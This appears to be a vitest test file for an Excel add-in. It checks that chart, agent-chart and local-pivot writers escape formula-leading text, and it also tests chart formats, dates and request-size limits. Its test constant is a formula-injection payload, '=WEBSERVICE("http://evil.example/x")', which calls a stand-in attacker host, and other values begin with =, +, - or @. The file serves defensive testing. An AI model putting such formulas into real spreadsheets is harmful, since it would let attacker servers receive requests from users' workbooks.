/**
 * Bug-10604 (SECURITY): the chart, agent-chart and local-pivot writers put
 * source values into new sheets through `range.values`. Office parses a string
 * there that starts with =, +, - or @ as a formula, so source text such as
 * `=WEBSERVICE(...)` became a live formula. Every data write must go through
 * the one literal-escaping helper that insert and refresh use
 * (`escapeLiteralStrings`), which prefixes such strings with an apostrophe.
 *
 * One test per writer: the three hook writers (chart data sheet, agent chart
 * data sheet, local-pivot data sheet) and the two chart source-block builders.
 */
import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { renderHook } from '@testing-library/react';
import { useExcel } from '../hooks/useExcel';
import { createChartOnSheet, prepareChartSource } from '../utils/excelCharts';
import { buildAgentChartPlan, createAgentChartOnSheet, type AgentChartPlan } from '../utils/agentChartPlan';
import { resolveAgentChartPlan, resolveFullResult } from '../utils/resolveFullResult';
import * as queryRouter from '../api/queryRouter';
import type { ExecuteResponse } from '../types/tessallite';
import type { ResultMeta } from '@tessallite/shared-ui';
import { toTurnResponse } from '@tessallite/shared-ui/utils/chatWire';
import { installExcelShim } from '../../tests-harness/lib/excelShim';
import { formatToExcelFormat } from '../utils/excelNumberFormat';
import { strings } from '../i18n/strings';

const PAYLOAD = '=WEBSERVICE("http://evil.example/x")';
const ESCAPED = `'${PAYLOAD}`;

/**
 * A permissive fake Office object graph: any member is a callable stub that
 * returns another fake, `items` is an empty list, and every `values`
 * assignment is recorded.
 */
function makeFakeOffice() {
  const valuesWrites: unknown[][][] = [];
  const numberFormatWrites: unknown[][][] = [];
  const requestBytes: number[] = [];
  const axisReads = { count: 0 };
  const encoder = new TextEncoder();
  let pendingBytes = 0;
  const make = (): unknown => {
    const store: Record<string | symbol, unknown> = {};
    const target = function fake() { return make(); };
    return new Proxy(target, {
      get(_t, prop) {
        if (prop === 'then') return undefined; // not a thenable
        if (prop === 'items') return [];
        if (prop === 'axes') axisReads.count += 1;
        if (prop === 'address') return 'Sheet!A1:B3';
        if (prop === 'hierarchies') {
          // Excel exposes the committed header: a staged first cell is
          // replaced by the one-cell write that follows the data blocks.
          const [first = '', ...rest] = valuesWrites[0]?.[0] ?? [];
          const restored = first === strings.toasts.incompleteTable
            ? valuesWrites.find(write => write.length === 1 && write[0].length === 1)?.[0][0] : first;
          return { load: () => {}, items: (valuesWrites[0] ? [restored, ...rest] : []).map(name => ({ name })) };
        }
        if (prop in store) return store[prop];
        return make();
      },
      set(_t, prop, value) {
        if (prop === 'values') valuesWrites.push(value as unknown[][]);
        if (prop === 'numberFormat') numberFormatWrites.push(value as unknown[][]);
        if (prop === 'values' || prop === 'numberFormat') {
          pendingBytes += encoder.encode(JSON.stringify(value)).length;
        }
        store[prop] = value;
        return true;
      },
      apply() { return make(); },
    });
  };
  const sync = async () => {
    if (pendingBytes > 5 * 1024 * 1024) throw new Error('Office request exceeded its payload limit');
    if (pendingBytes > 0) requestBytes.push(pendingBytes);
    pendingBytes = 0;
  };
  return { valuesWrites, numberFormatWrites, requestBytes, axisReads, make, sync };
}

let fake: ReturnType<typeof makeFakeOffice>;

beforeEach(() => {
  fake = makeFakeOffice();
  const context = fake.make() as Record<string, unknown>;
  context.sync = fake.sync;
  context.workbook = Object.assign(fake.make() as object, {
    functions: { date: () => ({ load() {}, value: 36526 }) },
  });
  vi.stubGlobal('Excel', {
    run: async (cb: (ctx: unknown) => Promise<unknown>) => cb(context),
    ChartSeriesBy: { columns: 'Columns' },
    ChartType: { line: 'Line', columnClustered: 'ColumnClustered', pie: 'Pie' },
    ChartAxisType: { category: 'Category', value: 'Value' },
    SheetVisibility: { hidden: 'Hidden' },
    AggregationFunction: { sum: 'Sum' },
  });
});

afterEach(() => {
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
});

function allCells(): unknown[] {
  return fake.valuesWrites.flat(2);
}

describe('Bug-10604: chart, agent-chart and local-pivot writers write source text literally', () => {
  it('insertChart: the chart data sheet escapes a formula-leading value', async () => {
    const { result } = renderHook(() => useExcel());
    await result.current.insertChart(['region', 'amount'], [[PAYLOAD, 5], ['West', 7]], 'columnClustered');

    expect(fake.valuesWrites.length).toBeGreaterThan(0);
    expect(fake.valuesWrites[0]).toEqual([['region', 'amount'], [ESCAPED, 5], ['West', 7]]);
    expect(allCells()).not.toContain(PAYLOAD);
  });

  it('insertAgentChart: the agent chart data sheet escapes a formula-leading value', async () => {
    const plan: AgentChartPlan = {
      chartType: 'columnClustered', agentChartType: 'bar',
      headers: ['city', '+London'], rows: [[PAYLOAD, 1], ['-Paris', 2]],
      plotRows: [[PAYLOAD, 1], ['-Paris', 2]],
      categoryAxisTitle: 'city', valueAxisTitle: 'amount',
    };
    const { result } = renderHook(() => useExcel());
    await result.current.insertAgentChart(plan);

    expect(fake.valuesWrites[0]).toEqual([['city', "'+London"], [ESCAPED, 1], ["'-Paris", 2]]);
    expect(allCells()).not.toContain(PAYLOAD);
  });

  it('keeps text members literal and sums local PivotTable measures with blanks', async () => {
    const excel = installExcelShim(['Sheet1']);
    try {
      const { result } = renderHook(() => useExcel());
      const rows = [[PAYLOAD, 5, ''], ['@x', '', 3], ['0042', 7, 6], [42, 9, 2]];
      await result.current.insertLocalPivot(['region', 'amount', 'units'], rows, {
        rowFields: ['region'], dataFields: ['amount', 'units'], columnFields: [], filterFields: [],
      }, undefined, undefined, undefined, {
        formatTokens: { amount: 'currency', units: 'integer' }, numberFormats: { units: '0" pcs"' }, currency: 'EUR',
      });

      expect(excel.workbook.allTables()[0].bodyRows).toEqual([
        [ESCAPED, 5, ''], ["'@x", '', 3], ['0042', 7, 6], [42, 9, 2],
      ]);
      const format = excel.workbook.ops('range.numberFormat')[0];
      expect(format?.detail).toEqual({ sheet: 'Pivot Data', address: 'A1', formats: [
        '@', '@', '@', '@', null, null, '@', null, null, '@', null, null, null, null, null,
      ] });
      expect(excel.workbook.log.indexOf(format)).toBeLessThan(excel.workbook.log.indexOf(excel.workbook.ops('range.values')[0]));
      expect(excel.workbook.allPivotTables()[0].dataHierarchies.values).toEqual([
        // Bug-19597: the measure's declared format, in the model's currency.
        { name: 'amount', summarizeBy: 'Sum', numberFormat: formatToExcelFormat('currency', 'EUR') },
        { name: 'units', summarizeBy: 'Sum', numberFormat: '0" pcs"' },
      ]);
    } finally {
      excel.restore();
    }
  });

  it('writes one distinct local PivotTable item per returned member', async () => {
    const excel = installExcelShim(['Sheet1']);
    try {
      const records = [
        { region: null, amount: 1 }, { region: '', amount: 2 }, { region: '(empty)', amount: 3 },
        { region: 'north', amount: 4 }, { region: 'North', amount: 5 }, { region: 7, amount: 6 },
      ];
      const columns = [{ key: 'region', role: 'dimension' as const }, { key: 'amount', role: 'measure' as const }];
      const rows = records.map(record => [record.region ?? '', record.amount]);
      const { result } = renderHook(() => useExcel());
      await result.current.insertLocalPivot(['region', 'amount'], rows, {
        rowFields: ['region'], dataFields: ['amount'], columnFields: [], filterFields: [],
      }, undefined, undefined, { columns, rows: records });

      expect(excel.workbook.allTables()[0].bodyRows).toEqual([
        ['(null)', 1], ['(empty)', 2], ['\\(empty)', 3], ['north (2)', 4], ['North', 5], [7, 6],
      ]);
    } finally {
      excel.restore();
    }
  });

  it('createChartOnSheet: the chart source block escapes a category label', async () => {
    const range = { values: [] as unknown[][] };
    const sheet = {
      getRangeByIndexes: vi.fn(() => range),
      charts: { add: vi.fn(() => ({ setPosition: vi.fn(), title: { text: '' } })) },
    };
    const rows = [[PAYLOAD, 5]];
    const source = prepareChartSource(['region', 'amount'], rows, {
      dimensions: { region: { title: 'Region', type: 'string' } },
      measures: { amount: { title: 'Amount', type: 'number' } },
    });
    await createChartOnSheet(
      { sync: fake.sync } as unknown as Excel.RequestContext,
      'ColumnClustered' as Excel.ChartType, sheet as unknown as Excel.Worksheet,
      source, rows.length,
    );
    expect(range.values).toEqual([['Category', 'amount'], [ESCAPED, 5]]);
  });

  it('createAgentChartOnSheet: the agent chart source block escapes labels and series names', async () => {
    const range = { values: [] as unknown[][] };
    const sheet = {
      getRangeByIndexes: vi.fn(() => range),
      charts: { add: vi.fn(() => ({ setPosition: vi.fn(), title: { text: '' } })) },
    };
    const plan: AgentChartPlan = {
      chartType: 'line', agentChartType: 'multi_line',
      headers: ['period', '=A1'], rows: [[PAYLOAD, 3]], plotRows: [[PAYLOAD, 3]],
      categoryAxisTitle: 'period', valueAxisTitle: 'amount',
    };
    await createAgentChartOnSheet({ sync: fake.sync } as unknown as Excel.RequestContext,
      sheet as unknown as Excel.Worksheet, plan, 1);
    expect(range.values).toEqual([['period', "'=A1"], [ESCAPED, 3]]);
  });
});

it('writes declared Agent chart dates into the table and keeps the plotted categories as text', async () => {
  const plan = buildAgentChartPlan({
    kind: 'tessallite.visual.v1',
    renderer: 'echarts',
    chart_type: 'multi_line',
    columns: ['posted', 'region', 'amount'],
    rows: [
      { posted: '2024-01-02', region: '0042', amount: 7 },
      { posted: '2024-01-01', region: 'West', amount: 8 },
      { posted: '2024-01-02', region: 'West', amount: 9 },
    ],
  }, new Map([['posted', 'date']]));
  if (!plan) throw new Error('Expected a chart plan');

  const { result } = renderHook(() => useExcel());
  await result.current.insertAgentChart(plan);

  const headers = ['posted', '0042', 'West'];
  expect(fake.valuesWrites).toEqual([
    [headers, [45293, 7, 9], [45292, '', 8]],
    [headers, ['2024-01-02', 7, 9], ['2024-01-01', '', 8]],
  ]);
  expect(fake.numberFormatWrites).toEqual([
    [['@', '@', '@'], ['yyyy-mm-dd', null, null], ['yyyy-mm-dd', null, null]],
    [['@', '@', '@'], ['@', null, null], ['@', null, null]],
  ]);
});

it('writes each typed Agent chart category and series with its own measure value', async () => {
  const plan = buildAgentChartPlan({
    kind: 'tessallite.visual.v1',
    renderer: 'echarts',
    chart_type: 'multi_line',
    columns: ['category', 'region', 'amount'],
    rows: [
      { category: 7, region: 'East', amount: 5 },
      { category: false, region: 'West', amount: 3 },
      { category: 7, region: 'West', amount: 8 },
      { category: '007', region: 'East', amount: 1 },
      { category: '7', region: 'East', amount: 4 },
      { category: 'false', region: 'East', amount: 2 },
      { category: '007', region: null, amount: 11 },
      { category: '007', region: '', amount: 12 },
    ],
  });
  if (!plan) throw new Error('Expected a chart plan');

  const { result } = renderHook(() => useExcel());
  await result.current.insertAgentChart(plan);

  const headers = ['category', 'East', 'West', 'NULL', '""'];
  expect(fake.valuesWrites).toEqual([
    [headers, [7, 5, 8, '', ''], [false, '', 3, '', ''], ['007', 1, '', 11, 12],
      ['"7"', 4, '', '', ''], ['"false"', 2, '', '', '']],
    [headers, ['7', 5, 8, '', ''], ['false', '', 3, '', ''], ['007', 1, '', 11, 12],
      ['"7"', 4, '', '', ''], ['"false"', 2, '', '', '']],
  ]);
});

it('writes distinct labels for NULL and empty-text pie members', async () => {
  const plan = buildAgentChartPlan({
    kind: 'tessallite.visual.v1',
    renderer: 'echarts',
    chart_type: 'pie',
    columns: ['region', 'amount'],
    rows: [{ region: null, amount: 11 }, { region: '', amount: 12 }],
  });
  if (!plan) throw new Error('Expected a pie chart plan');
  const { result } = renderHook(() => useExcel());
  await result.current.insertAgentChart(plan);

  const values = [['region', 'amount'], ['NULL', 11], ['""', 12]];
  expect(fake.valuesWrites).toEqual([values, values]);
  // A pie has no axes: Excel refuses axis titles on it.
  expect(fake.axisReads.count).toBe(0);
});

it.each(['chart', 'agent chart', 'local pivot'] as const)(
  'writes every row of a large %s within the Office request limit', async kind => {
    const { result } = renderHook(() => useExcel());
    const headers = ['region', 'amount'];
    // The values fit in one request. The values together with their formats do not.
    const label = 'é"'.repeat(1307);
    const rows = Array.from({ length: 1000 }, (_, i) => [`${i} ${label}`, i]);
    if (kind === 'chart') {
      await result.current.insertChart(headers, rows, 'columnClustered');
    } else if (kind === 'agent chart') {
      await result.current.insertAgentChart({
        chartType: 'columnClustered', agentChartType: 'bar', headers, rows, plotRows: rows,
        categoryAxisTitle: 'region', valueAxisTitle: 'amount',
      });
    } else {
      await result.current.insertLocalPivot(headers, rows, {
        rowFields: ['region'], dataFields: ['amount'], columnFields: [], filterFields: [],
      });
    }
    // A multi-request write stages a warning in the header and restores it
    // only after every data block has been written.
    const written = fake.valuesWrites.flat();
    expect(written.slice(0, rows.length + 2)).toEqual([
      [strings.toasts.incompleteTable, 'amount'], ...rows, ['region']]);
    if (kind !== 'local pivot') {
      expect(written.slice(rows.length + 3, 2 * rows.length + 3)).toEqual(rows);
    }
    expect(fake.requestBytes.length).toBeGreaterThanOrEqual(kind === 'local pivot' ? 2 : 4);
  },
);

it('removes an unfinished chart sheet when a backing-data batch fails', async () => {
  const excel = installExcelShim(['Chart Data']);
  try {
    const sync = excel.workbook.sync.bind(excel.workbook);
    vi.spyOn(excel.workbook, 'sync')
      .mockImplementationOnce(sync)
      .mockImplementationOnce(sync)
      .mockImplementationOnce(() => { throw new Error('Backing write failed'); });
    const { result } = renderHook(() => useExcel());
    const rows = Array.from({ length: 1000 }, (_, i) => ['é"'.repeat(1307), i]);

    await expect(result.current.insertChart(['region', 'amount'], rows, 'columnClustered'))
      .rejects.toThrow('Backing write failed');

    expect(excel.workbook.sheet('Chart Data')).toBeDefined();
    expect(excel.workbook.sheet('Chart Data (1)')).toBeUndefined();
  } finally {
    excel.restore();
  }
});


const completeResult: ResultMeta = {
  version: 1, result_id: 'result', completeness: 'complete', overflow: false, reasons: [],
  rows_returned: 2, effective_row_limit: 100, limit_source: 'system_default',
  user_requested_limit: null, total_rows: 2, total_rows_lower_bound: 2,
};

const chartScope = { projectId: 'p1', modelId: 'm1', activePersonaId: null };

it.each<{
  chart_type: string;
  columns: string[];
  rows: Record<string, string | number>[];
  seriesMembers?: { key: string; label: string }[];
  values: (string | number)[][];
  formatMetadata: NonNullable<ExecuteResponse['chart_formats']>;
  formats: (string | null)[][];
}>([
  {
    chart_type: "grouped_bar",
    columns: ["region", "ratio", "amount"],
    rows: [{ region: "42", ratio: 42, amount: 1234.56 }, { region: "42", ratio: 7, amount: 12 }],
    values: [["42", 42, 1234.56], ['"42"', 7, 12]],
    formatMetadata: { measure_formats: { ratio: 'integer', amount: 'decimal_2dp' }, worksheet_formats: {}, currency_semantics: 'not_applicable' },
    formats: [["#,##0", "#,##0.00"], ["#,##0", "#,##0.00"]],
  },
  {
    chart_type: "multi_line",
    columns: ["region", "series", "amount"],
    rows: [{ region: "42", series: "5", amount: 12.5 }, { region: "42", series: "5", amount: -20 }],
    seriesMembers: [{ key: 'numeric-series', label: '5' }, { key: 'text-series', label: '"5"' }],
    values: [["42", 12.5, ""], ['"42"', "", -20]],
    formatMetadata: {
      measure_formats: { amount: '0.000%' },
      worksheet_formats: { amount: '0.000%' },
      currency_semantics: 'not_applicable',
    },
    formats: [['0.000%', '0.000%'], ['0.000%', '0.000%']],
  },
  {
    chart_type: "pie",
    columns: ["region", "ratio"],
    rows: [{ region: "42", ratio: 42 }, { region: "42", ratio: 7 }],
    values: [["42", 42], ['"42"', 7]],
    formatMetadata: { measure_formats: { ratio: null }, worksheet_formats: {}, currency_semantics: 'not_applicable' },
    formats: [[null], [null]],
  },
])("writes fresh formats and typed captions to both $chart_type worksheet blocks", async (sample) => {
  const original = { ...sample.rows[0], ...('ratio' in sample.rows[0] ? { ratio: 0.42 } : {}) };
  const turn = toTurnResponse({
    id: 'turn', user_message: 'Show the result', answer_text: 'Result',
    query_result_sample: [original], query_result_rows: 2, result_meta: completeResult,
    semantic_query: { measures: sample.columns.filter(column => column !== 'region' && column !== 'series'),
      dimensions: sample.seriesMembers ? ['region', 'series'] : ['region'] },
    rendered_output: JSON.stringify({
      kind: 'tessallite.visual.v1', renderer: 'echarts',
      chart_type: sample.chart_type, columns: sample.columns, rows: [original],
      measure_formats: { ratio: 'percent_2dp', amount: 'currency' },
      worksheet_formats: { ratio: '0.0%', amount: '$#,##0.00' },
      currency_code: 'USD',
    }),
  });
  const response: ExecuteResponse = {
    query: {
      measures: [], dimensions: [], filters: [], measure_filters: [],
      order_by: [], limit: sample.rows.length, offset: 0, persona_id: null,
    },
    data: sample.rows,
    result_meta: completeResult,
    chart_members: {
      region: [{ key: 'numeric-region', label: '42' }, { key: 'text-region', label: '"42"' }],
      ...(sample.seriesMembers ? { series: sample.seriesMembers } : {}),
    },
    chart_formats: sample.formatMetadata,
  };
  vi.spyOn(queryRouter, 'executeQuery').mockResolvedValue(response);
  const showToast = vi.fn();
  const plan = await resolveAgentChartPlan(turn, (saved, includeChartMembers) =>
    resolveFullResult(saved, { ...chartScope, includeChartMembers }, showToast), showToast);
  if (!plan) throw new Error("Expected a chart plan");

  const { result } = renderHook(() => useExcel());
  await result.current.insertAgentChart(plan);

  const headers = sample.seriesMembers ? ['region', '5', '"5"'] : sample.columns;
  const values = [headers, ...sample.values];
  expect(fake.valuesWrites).toEqual([values, values]);
  const formats = [headers.map(() => "@"), ...sample.formats.map(row => ["@", ...row])];
  expect(fake.numberFormatWrites).toEqual([formats, formats]);
});
